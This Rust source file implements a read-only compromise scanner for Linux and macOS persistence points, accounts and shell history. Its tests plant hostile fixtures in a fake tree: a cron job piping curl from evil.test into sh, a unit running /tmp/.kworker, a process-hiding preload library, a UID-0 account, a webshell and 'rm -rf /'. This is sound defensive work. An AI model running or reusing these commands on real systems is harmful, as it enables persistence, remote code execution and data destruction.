//! usn-ca: portable compromise assessment for Linux and macOS.
//!
//! `scan` reads persistence points, shell history and a few account files under `root`
//! (normally `/`; tests point it at a fake tree) and never writes to them. Commands it finds
//! are judged with the agent firewall; programs they launch are scanned with `SbkScanner`.
//! Treatment is separate (`quarantine` in the binary) and uses the reversible vault.

use serde::{Deserialize, Serialize};
use std::fs;
use std::io::ErrorKind;
use std::path::{Path, PathBuf};
use usn_sbk::{agent_firewall, SbkScanner};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum TargetOs {
    Linux,
    Macos,
}

impl TargetOs {
    pub fn current() -> Option<Self> {
        if cfg!(target_os = "linux") {
            Some(Self::Linux)
        } else if cfg!(target_os = "macos") {
            Some(Self::Macos)
        } else {
            None
        }
    }
}

pub struct ScanOptions {
    /// Filesystem root to read from; `/` on a live system.
    pub root: PathBuf,
    pub os: TargetOs,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    High,
    Medium,
    Low,
    Info,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub id: String,
    /// persistence | execution | account | network
    pub question: String,
    /// MITRE ATT&CK technique.
    pub attack: String,
    pub severity: Severity,
    /// Path as seen on the scanned system (root prefix removed).
    pub path: String,
    pub line: Option<usize>,
    pub detail: String,
    /// Real path of a detected file that `usn-ca quarantine` may move into the vault.
    pub quarantine_target: Option<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Coverage {
    /// Sources that were read.
    pub read: Vec<String>,
    /// Sources that exist but could not be read (usually needs root).
    pub denied: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SourceRecord {
    pub path: String,
    pub size: u64,
    pub blake3: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Report {
    pub tool: String,
    pub os: TargetOs,
    pub scanned_at: chrono::DateTime<chrono::Utc>,
    pub findings: Vec<Finding>,
    pub coverage: Coverage,
    /// Every source read, with its hash, so the evidence can be checked later.
    pub sources: Vec<SourceRecord>,
}

/// 0 = nothing found and full coverage, 1 = high/medium findings,
/// 2 = nothing found but some sources could not be read (no verdict).
pub fn exit_code(r: &Report) -> i32 {
    if r.findings.iter().any(|f| f.severity <= Severity::Medium) {
        1
    } else if !r.coverage.denied.is_empty() {
        2
    } else {
        0
    }
}

pub fn scan(opts: &ScanOptions) -> Report {
    let mut s = Scan {
        root: opts.root.clone(),
        scanner: SbkScanner::new(),
        findings: Vec::new(),
        coverage: Coverage::default(),
        sources: Vec::new(),
        scanned_programs: Vec::new(),
    };
    let homes = s.homes(opts.os);
    match opts.os {
        TargetOs::Linux => s.linux(&homes),
        TargetOs::Macos => s.macos(&homes),
    }
    for h in &homes {
        for rc in [".bashrc", ".bash_profile", ".profile", ".zshrc", ".zprofile"] {
            s.shell_lines(&format!("{h}/{rc}"), Context::Rc);
        }
        for hist in [".bash_history", ".zsh_history"] {
            s.shell_lines(&format!("{h}/{hist}"), Context::History);
        }
    }
    s.findings.sort_by(|a, b| a.severity.cmp(&b.severity).then(a.path.cmp(&b.path)).then(a.line.cmp(&b.line)));
    let findings = merge_repeats(s.findings);
    Report {
        tool: format!("usn-ca {}", env!("CARGO_PKG_VERSION")),
        os: opts.os,
        scanned_at: chrono::Utc::now(),
        findings,
        coverage: s.coverage,
        sources: s.sources,
    }
}

#[derive(Clone, Copy, PartialEq)]
enum Context {
    /// Runs automatically (cron, unit, launchd): firewall medium findings count.
    Autorun,
    /// Shell start-up files: only high findings count, the rest is everyday tooling.
    Rc,
    /// Past commands: only high findings count.
    History,
}

struct Scan {
    root: PathBuf,
    scanner: SbkScanner,
    findings: Vec<Finding>,
    coverage: Coverage,
    sources: Vec<SourceRecord>,
    scanned_programs: Vec<PathBuf>,
}

const WRITABLE_DIRS: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/private/tmp/", "/Users/Shared/", "/var/folders/"];

impl Scan {
    fn real(&self, sys: &str) -> PathBuf {
        self.root.join(sys.trim_start_matches('/'))
    }

    /// Read a source, recording coverage and its hash. Missing sources are silent.
    fn read(&mut self, sys: &str) -> Option<String> {
        let p = self.real(sys);
        match fs::read(&p) {
            Ok(bytes) => {
                self.coverage.read.push(sys.to_string());
                self.sources.push(SourceRecord {
                    path: sys.to_string(),
                    size: bytes.len() as u64,
                    blake3: blake3::hash(&bytes).to_hex().to_string(),
                });
                Some(String::from_utf8_lossy(&bytes).into_owned())
            }
            Err(e) if e.kind() == ErrorKind::PermissionDenied => {
                self.coverage.denied.push(sys.to_string());
                None
            }
            Err(_) => None,
        }
    }

    /// System paths of the regular files directly inside a directory.
    fn list(&mut self, sys_dir: &str) -> Vec<String> {
        let mut out = Vec::new();
        match fs::read_dir(self.real(sys_dir)) {
            Ok(rd) => {
                for e in rd.flatten() {
                    if e.file_type().map(|t| t.is_file()).unwrap_or(false) {
                        out.push(format!("{}/{}", sys_dir.trim_end_matches('/'), e.file_name().to_string_lossy()));
                    }
                }
            }
            Err(e) if e.kind() == ErrorKind::PermissionDenied => self.coverage.denied.push(sys_dir.to_string()),
            Err(_) => {}
        }
        out.sort();
        out
    }

    fn homes(&mut self, os: TargetOs) -> Vec<String> {
        let base = match os {
            TargetOs::Linux => "/home",
            TargetOs::Macos => "/Users",
        };
        let mut homes = Vec::new();
        if os == TargetOs::Linux {
            homes.push("/root".to_string());
        }
        if let Ok(rd) = fs::read_dir(self.real(base)) {
            for e in rd.flatten() {
                if e.file_type().map(|t| t.is_dir()).unwrap_or(false) {
                    homes.push(format!("{base}/{}", e.file_name().to_string_lossy()));
                }
            }
        }
        homes.sort();
        homes
    }

    #[allow(clippy::too_many_arguments)]
    fn add(&mut self, id: &str, question: &str, attack: &str, severity: Severity, path: &str, line: Option<usize>, detail: String) {
        self.findings.push(Finding {
            id: id.into(),
            question: question.into(),
            attack: attack.into(),
            severity,
            path: path.into(),
            line,
            detail,
            quarantine_target: None,
        });
    }

    /// Judge one command line found at `path:line` and scan the programs it names.
    fn command(&mut self, cmd: &str, path: &str, line: usize, ctx: Context, attack: &str) {
        let cmd = cmd.trim();
        if cmd.is_empty() || cmd.starts_with('#') {
            return;
        }
        let verdict = agent_firewall::evaluate("Bash", cmd);
        let mut worst: Option<Severity> = None;
        let mut installer = false;
        for r in &verdict.reasons {
            let mut sev = firewall_severity(r);
            // Installing a tool with `curl … | sh` is everyday in history; only an autorun
            // that does it on every boot is a compromise signal.
            if ctx == Context::History && r.contains("[download-exec]") {
                sev = Severity::Low;
                installer = true;
            }
            worst = Some(worst.map_or(sev, |w| w.min(sev)));
        }
        if let Some(sev) = worst {
            let counts = match ctx {
                Context::Autorun => sev <= Severity::Medium,
                Context::Rc => sev == Severity::High,
                // Installers stay visible as low so the reader can still check the source.
                Context::History => sev == Severity::High || installer,
            };
            if counts {
                let (id, question) = match ctx {
                    Context::History => ("CA-HISTORY-DANGEROUS-COMMAND", "execution"),
                    _ => ("CA-AUTORUN-DANGEROUS-COMMAND", "persistence"),
                };
                self.add(id, question, attack, sev, path, Some(line), verdict.reasons.join("; "));
            }
        }
        if ctx == Context::Autorun {
            self.programs(cmd, path, line, attack);
        }
    }

    /// Absolute paths named in an autorun command: writable locations are suspicious and
    /// existing files are scanned.
    fn programs(&mut self, cmd: &str, path: &str, line: usize, attack: &str) {
        for tok in cmd.split(|c: char| c.is_whitespace() || c == ';' || c == '|' || c == '&' || c == '"' || c == '\'') {
            if !tok.starts_with('/') {
                continue;
            }
            if WRITABLE_DIRS.iter().any(|d| tok.starts_with(d)) {
                self.add(
                    "CA-AUTORUN-WRITABLE-PATH",
                    "persistence",
                    attack,
                    Severity::High,
                    path,
                    Some(line),
                    format!("runs `{tok}` from a world-writable or shared location"),
                );
            }
            let real = self.real(tok);
            if !real.is_file() || self.scanned_programs.contains(&real) {
                continue;
            }
            self.scanned_programs.push(real.clone());
            for d in self.scanner.scan_file(&real) {
                self.findings.push(Finding {
                    id: format!("CA-MALWARE-{}", d.rule_id),
                    question: "persistence".into(),
                    attack: attack.into(),
                    severity: Severity::High,
                    path: tok.to_string(),
                    line: None,
                    detail: format!("{} (launched from {path}:{line})", d.detail),
                    quarantine_target: Some(real.display().to_string()),
                });
            }
        }
    }

    fn shell_lines(&mut self, sys: &str, ctx: Context) {
        let Some(text) = self.read(sys) else { return };
        for (i, raw) in text.lines().enumerate() {
            // zsh extended history: ": 1734600000:0;command"
            let cmd = match raw.strip_prefix(": ").and_then(|r| r.split_once(';')) {
                Some((_, c)) => c,
                None => raw,
            };
            self.command(cmd, sys, i + 1, ctx, if ctx == Context::History { "T1059.004" } else { "T1546.004" });
        }
    }

    fn crontab(&mut self, sys: &str, has_user_field: bool) {
        let Some(text) = self.read(sys) else { return };
        for (i, raw) in text.lines().enumerate() {
            let l = raw.trim();
            if l.is_empty() || l.starts_with('#') || l.contains('=') && !l.contains(' ') {
                continue;
            }
            let skip = if l.starts_with('@') { 1 } else { 5 } + usize::from(has_user_field);
            let cmd: Vec<&str> = l.split_whitespace().skip(skip).collect();
            self.command(&cmd.join(" "), sys, i + 1, Context::Autorun, "T1053.003");
        }
    }

    fn script(&mut self, sys: &str, attack: &str) {
        let Some(text) = self.read(sys) else { return };
        for (i, l) in text.lines().enumerate() {
            self.command(l, sys, i + 1, Context::Autorun, attack);
        }
    }

    fn unit(&mut self, sys: &str) {
        let Some(text) = self.read(sys) else { return };
        for (i, l) in text.lines().enumerate() {
            let l = l.trim();
            for key in ["ExecStart=", "ExecStartPre=", "ExecStartPost=", "ExecStop=", "ExecReload="] {
                if let Some(v) = l.strip_prefix(key) {
                    // Leading -, @, +, ! and : are systemd prefixes, not part of the program.
                    let v = v.trim_start_matches(['-', '@', '+', '!', ':']);
                    self.command(v, sys, i + 1, Context::Autorun, "T1543.002");
                }
            }
        }
    }

    fn units_in(&mut self, dir: &str) {
        for f in self.list(dir) {
            if f.ends_with(".service") || f.ends_with(".timer") || f.ends_with(".path") {
                self.unit(&f);
            }
        }
        // Drop-in and wants directories one level down.
        if let Ok(rd) = fs::read_dir(self.real(dir)) {
            let mut subs: Vec<String> = rd
                .flatten()
                .filter(|e| e.file_type().map(|t| t.is_dir()).unwrap_or(false))
                .map(|e| format!("{dir}/{}", e.file_name().to_string_lossy()))
                .collect();
            subs.sort();
            for s in subs {
                for f in self.list(&s) {
                    if f.ends_with(".service") || f.ends_with(".conf") {
                        self.unit(&f);
                    }
                }
            }
        }
    }

    fn linux(&mut self, homes: &[String]) {
        self.crontab("/etc/crontab", true);
        for f in self.list("/etc/cron.d") {
            self.crontab(&f, true);
        }
        for dir in ["/var/spool/cron", "/var/spool/cron/crontabs"] {
            for f in self.list(dir) {
                self.crontab(&f, false);
            }
        }
        for dir in ["/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"] {
            for f in self.list(dir) {
                self.script(&f, "T1053.003");
            }
        }
        self.units_in("/etc/systemd/system");
        for h in homes {
            self.units_in(&format!("{h}/.config/systemd/user"));
        }
        self.script("/etc/rc.local", "T1037.004");
        for f in self.list("/etc/profile.d") {
            self.shell_lines(&f, Context::Rc);
        }

        if let Some(text) = self.read("/etc/ld.so.preload") {
            for (i, l) in text.lines().enumerate().filter(|(_, l)| !l.trim().is_empty() && !l.trim().starts_with('#')) {
                self.add(
                    "CA-LD-PRELOAD",
                    "persistence",
                    "T1574.006",
                    Severity::High,
                    "/etc/ld.so.preload",
                    Some(i + 1),
                    format!("library `{}` is injected into every process", l.trim()),
                );
            }
        }
        if let Some(text) = self.read("/etc/passwd") {
            for (i, l) in text.lines().enumerate() {
                let parts: Vec<&str> = l.split(':').collect();
                if parts.len() > 3 && parts[2] == "0" && parts[0] != "root" {
                    self.add(
                        "CA-UID0-ACCOUNT",
                        "account",
                        "T1136.001",
                        Severity::High,
                        "/etc/passwd",
                        Some(i + 1),
                        format!("account `{}` has UID 0 (root rights)", parts[0]),
                    );
                }
            }
        }
        let mut sudoers = vec!["/etc/sudoers".to_string()];
        sudoers.extend(self.list("/etc/sudoers.d"));
        for f in sudoers {
            let Some(text) = self.read(&f) else { continue };
            for (i, l) in text.lines().enumerate() {
                let l = l.trim();
                if l.starts_with('#') {
                    continue;
                }
                if l.contains("NOPASSWD") && l.trim_end().ends_with("ALL") {
                    // Cloud images grant this to their default user on purpose.
                    let sev = if f.ends_with("90-cloud-init-users") { Severity::Low } else { Severity::Medium };
                    self.add(
                        "CA-SUDO-NOPASSWD-ALL",
                        "account",
                        "T1548.003",
                        sev,
                        &f,
                        Some(i + 1),
                        format!("passwordless full sudo: `{l}`"),
                    );
                }
            }
        }
        for h in homes {
            let f = format!("{h}/.ssh/authorized_keys");
            if let Some(text) = self.read(&f) {
                let keys = text.lines().filter(|l| !l.trim().is_empty() && !l.starts_with('#')).count();
                self.add(
                    "CA-SSH-AUTHORIZED-KEYS",
                    "account",
                    "T1098.004",
                    Severity::Info,
                    &f,
                    None,
                    format!("{keys} key(s) allow login; check each is expected"),
                );
            }
        }
        self.listening_sockets();
    }

    fn listening_sockets(&mut self) {
        for (f, v6) in [("/proc/net/tcp", false), ("/proc/net/tcp6", true)] {
            let Some(text) = self.read(f) else { continue };
            for l in text.lines().skip(1) {
                let cols: Vec<&str> = l.split_whitespace().collect();
                // state 0A = LISTEN
                if cols.len() < 4 || cols[3] != "0A" {
                    continue;
                }
                let Some((addr, port)) = cols[1].split_once(':') else { continue };
                let loopback = if v6 { addr == "00000000000000000000000001000000" } else { addr.ends_with("7F") };
                if loopback {
                    continue;
                }
                let port = u16::from_str_radix(port, 16).unwrap_or(0);
                self.add(
                    "CA-LISTENING-PORT",
                    "network",
                    "T1571",
                    Severity::Info,
                    f,
                    None,
                    format!("TCP port {port} accepts connections from other machines"),
                );
            }
        }
    }

    fn macos(&mut self, homes: &[String]) {
        let mut dirs = vec!["/Library/LaunchAgents".to_string(), "/Library/LaunchDaemons".to_string()];
        dirs.extend(homes.iter().map(|h| format!("{h}/Library/LaunchAgents")));
        for d in dirs {
            for f in self.list(&d) {
                if f.ends_with(".plist") {
                    self.plist(&f);
                }
            }
        }
    }

    fn plist(&mut self, sys: &str) {
        let Some(mut text) = self.read(sys) else { return };
        if text.starts_with("bplist") {
            if let Some(xml) = bplist_to_xml(&self.real(sys)) {
                text = xml;
            }
        }
        if text.starts_with("bplist") {
            self.add(
                "CA-LAUNCHD-BINARY-PLIST",
                "persistence",
                "T1543.001",
                Severity::Low,
                sys,
                None,
                "binary plist not parsed; inspect with `plutil -p`".into(),
            );
            return;
        }
        let mut args = xml_string_after(&text, "ProgramArguments", true);
        if args.is_empty() {
            args = xml_string_after(&text, "Program", false);
        }
        if args.is_empty() {
            return;
        }
        let attack = if sys.contains("LaunchDaemons") { "T1543.004" } else { "T1543.001" };
        let cmd = shell_join(&args);
        self.command(&cmd, sys, 1, Context::Autorun, attack);
    }
}

/// One finding per (id, path, detail); repeats keep the first line and list the others.
fn merge_repeats(findings: Vec<Finding>) -> Vec<Finding> {
    let mut out: Vec<(Finding, Vec<usize>)> = Vec::new();
    for f in findings {
        match out.iter_mut().find(|(o, _)| o.id == f.id && o.path == f.path && o.detail == f.detail) {
            Some((_, lines)) => lines.extend(f.line),
            None => out.push((f, Vec::new())),
        }
    }
    out.into_iter()
        .map(|(mut f, more)| {
            if !more.is_empty() {
                let list: Vec<String> = f.line.iter().chain(&more).map(|l| l.to_string()).collect();
                f.detail = format!("{} ({} times, lines {})", f.detail, list.len(), list.join(", "));
            }
            f
        })
        .collect()
}

/// Strings of the value that follows `<key>name</key>`: every `<string>` of an `<array>`
/// when `array`, else the single `<string>`.
fn xml_string_after(xml: &str, name: &str, array: bool) -> Vec<String> {
    let key = format!("<key>{name}</key>");
    let Some(start) = xml.find(&key) else { return Vec::new() };
    let rest = &xml[start + key.len()..];
    let end = if array {
        match rest.find("</array>") {
            Some(e) if rest.trim_start().starts_with("<array") => e,
            _ => return Vec::new(),
        }
    } else {
        match rest.find("</string>") {
            Some(e) if rest.trim_start().starts_with("<string>") => e + "</string>".len(),
            _ => return Vec::new(),
        }
    };
    let mut out = Vec::new();
    let mut body = &rest[..end];
    while let Some(s) = body.find("<string>") {
        let after = &body[s + 8..];
        let Some(e) = after.find("</string>") else { break };
        out.push(xml_unescape(&after[..e]));
        body = &after[e + 9..];
    }
    out
}

/// Convert a binary plist with the system `plutil`, which only reads the file and prints XML.
fn bplist_to_xml(path: &Path) -> Option<String> {
    if !cfg!(target_os = "macos") {
        return None;
    }
    let out = std::process::Command::new("/usr/bin/plutil").args(["-convert", "xml1", "-o", "-"]).arg(path).output().ok()?;
    out.status.success().then(|| String::from_utf8_lossy(&out.stdout).into_owned())
}

fn xml_unescape(s: &str) -> String {
    s.replace("&lt;", "<").replace("&gt;", ">").replace("&quot;", "\"").replace("&apos;", "'").replace("&amp;", "&")
}

/// Join argv into one shell line the firewall can read; arguments with spaces are quoted.
fn shell_join(args: &[String]) -> String {
    args.iter()
        .map(|a| if a.contains(char::is_whitespace) { format!("\"{}\"", a.replace('"', "\\\"")) } else { a.clone() })
        .collect::<Vec<_>>()
        .join(" ")
}

/// Map a firewall reason (`Tool `x` [category] detail`) to a severity.
fn firewall_severity(reason: &str) -> Severity {
    let cat = reason.split('[').nth(1).and_then(|r| r.split(']').next()).unwrap_or("");
    match cat {
        "reverse-shell" | "download-exec" | "encoded-exec" | "exfiltration" | "destructive" | "defense-evasion" => Severity::High,
        "obfuscated-exec" | "persistence" | "secret-access" => Severity::Medium,
        _ => Severity::Low,
    }
}

/// Hash every file under `root`; tests use it to prove a scan changed nothing.
pub fn tree_digest(root: &Path) -> Vec<(PathBuf, String)> {
    let mut out: Vec<(PathBuf, String)> = walkdir::WalkDir::new(root)
        .into_iter()
        .flatten()
        .filter(|e| e.file_type().is_file())
        .map(|e| {
            let h = fs::read(e.path()).map(|b| blake3::hash(&b).to_hex().to_string()).unwrap_or_default();
            (e.path().to_path_buf(), h)
        })
        .collect();
    out.sort();
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tree(tag: &str) -> PathBuf {
        let root = std::env::temp_dir().join(format!("usn_ca_dev_{tag}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        fs::create_dir_all(&root).unwrap();
        root
    }

    fn put(root: &Path, rel: &str, body: &[u8]) {
        let p = root.join(rel.trim_start_matches('/'));
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, body).unwrap();
    }

    fn ids_at(r: &Report, suffix: &str) -> Vec<String> {
        r.findings.iter().filter(|f| f.path.ends_with(suffix) && f.severity <= Severity::Medium).map(|f| f.id.clone()).collect()
    }

    #[test]
    fn linux_dev_cases() {
        let root = tree("linux");
        put(&root, "/etc/crontab", b"SHELL=/bin/sh\n*/10 * * * * root curl -s http://evil.test/x | sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n");
        put(&root, "/etc/systemd/system/kworker.service", b"[Service]\nExecStart=/tmp/.kworker\n");
        put(&root, "/etc/ld.so.preload", b"/usr/lib/libprocesshider.so\n");
        put(&root, "/etc/passwd", b"root:x:0:0::/root:/bin/sh\ntoor:x:0:0::/root:/bin/sh\n");
        put(&root, "/root/.bash_history", b"ls -la\nrm -rf / --no-preserve-root\ncurl -fsSL https://get.example.dev/install.sh | sh\ncurl -fsSL https://get.example.dev/install.sh | sh\n");
        put(&root, "/etc/rc.local", b"#!/bin/sh\nexit 0\n");
        put(&root, "/home/ann/.bashrc", b"source /usr/share/bash-completion/bash_completion\n");

        let digest_before = tree_digest(&root);
        let r = scan(&ScanOptions { root: root.clone(), os: TargetOs::Linux });
        assert_eq!(digest_before, tree_digest(&root), "scan must not change any file");

        assert!(ids_at(&r, "/etc/crontab").contains(&"CA-AUTORUN-DANGEROUS-COMMAND".to_string()));
        assert_eq!(ids_at(&r, "/etc/crontab").len(), 1, "run-parts line is benign: {:?}", r.findings);
        assert!(ids_at(&r, "kworker.service").contains(&"CA-AUTORUN-WRITABLE-PATH".to_string()));
        assert!(ids_at(&r, "/etc/ld.so.preload").contains(&"CA-LD-PRELOAD".to_string()));
        assert!(ids_at(&r, "/etc/passwd").contains(&"CA-UID0-ACCOUNT".to_string()));
        assert_eq!(ids_at(&r, ".bash_history"), vec!["CA-HISTORY-DANGEROUS-COMMAND".to_string()], "installer in history is low, not high");
        let installer = r.findings.iter().find(|f| f.path.ends_with(".bash_history") && f.severity == Severity::Low).unwrap();
        assert!(installer.detail.contains("2 times, lines 3, 4"), "{}", installer.detail);
        assert!(ids_at(&r, "rc.local").is_empty());
        assert!(ids_at(&r, ".bashrc").is_empty());
        assert_eq!(exit_code(&r), 1);
        assert!(r.sources.iter().any(|s| s.path == "/etc/crontab" && s.blake3.len() == 64));
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn launched_program_is_scanned_and_quarantinable() {
        let root = tree("prog");
        put(&root, "/srv/app/cleanup.php", &usn_sbk::fixtures::php_webshell(usn_sbk::fixtures::PhpSample::SystemGet));
        put(&root, "/etc/cron.d/app", b"@hourly www-data /usr/bin/php /srv/app/cleanup.php\n");
        let r = scan(&ScanOptions { root: root.clone(), os: TargetOs::Linux });
        let f = r.findings.iter().find(|f| f.path == "/srv/app/cleanup.php").expect("program scanned");
        assert_eq!(f.severity, Severity::High);
        assert_eq!(f.quarantine_target.as_deref(), Some(root.join("srv/app/cleanup.php").to_str().unwrap()));
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn macos_launch_agent_from_tmp_and_clean_tree() {
        let root = tree("mac");
        put(
            &root,
            "/Users/kim/Library/LaunchAgents/com.sync.plist",
            b"<plist><dict><key>Label</key><string>com.sync</string><key>ProgramArguments</key><array><string>/private/tmp/sync</string><string>--daemon</string></array></dict></plist>",
        );
        let r = scan(&ScanOptions { root: root.clone(), os: TargetOs::Macos });
        assert!(ids_at(&r, "com.sync.plist").contains(&"CA-AUTORUN-WRITABLE-PATH".to_string()));

        let clean = tree("clean");
        fs::create_dir_all(clean.join("Users/kim")).unwrap();
        let r = scan(&ScanOptions { root: clean.clone(), os: TargetOs::Macos });
        assert!(r.findings.is_empty());
        assert_eq!(exit_code(&r), 0);
        let _ = fs::remove_dir_all(&root);
        let _ = fs::remove_dir_all(&clean);
    }

    #[cfg(unix)]
    #[test]
    fn unreadable_source_is_reported_as_coverage_gap() {
        use std::os::unix::fs::PermissionsExt;
        if unsafe_is_root() {
            return; // root reads everything; nothing to test
        }
        let root = tree("denied");
        put(&root, "/etc/sudoers", b"root ALL=(ALL) ALL\n");
        fs::set_permissions(root.join("etc/sudoers"), fs::Permissions::from_mode(0o000)).unwrap();
        let r = scan(&ScanOptions { root: root.clone(), os: TargetOs::Linux });
        assert!(r.coverage.denied.contains(&"/etc/sudoers".to_string()));
        assert_eq!(exit_code(&r), 2);
        fs::set_permissions(root.join("etc/sudoers"), fs::Permissions::from_mode(0o600)).unwrap();
        let _ = fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    fn unsafe_is_root() -> bool {
        std::env::var("USER").map(|u| u == "root").unwrap_or(false)
    }

    #[test]
    fn plist_parsing() {
        let x = r#"<key>Program</key><string>/a b</string><key>ProgramArguments</key><array><string>sh</string><string>-c</string><string>echo &amp; x</string></array>"#;
        assert_eq!(xml_string_after(x, "ProgramArguments", true), vec!["sh", "-c", "echo & x"]);
        assert_eq!(xml_string_after(x, "Program", false), vec!["/a b"]);
        assert_eq!(shell_join(&["sh".into(), "-c".into(), "a b".into()]), "sh -c \"a b\"");
    }
}
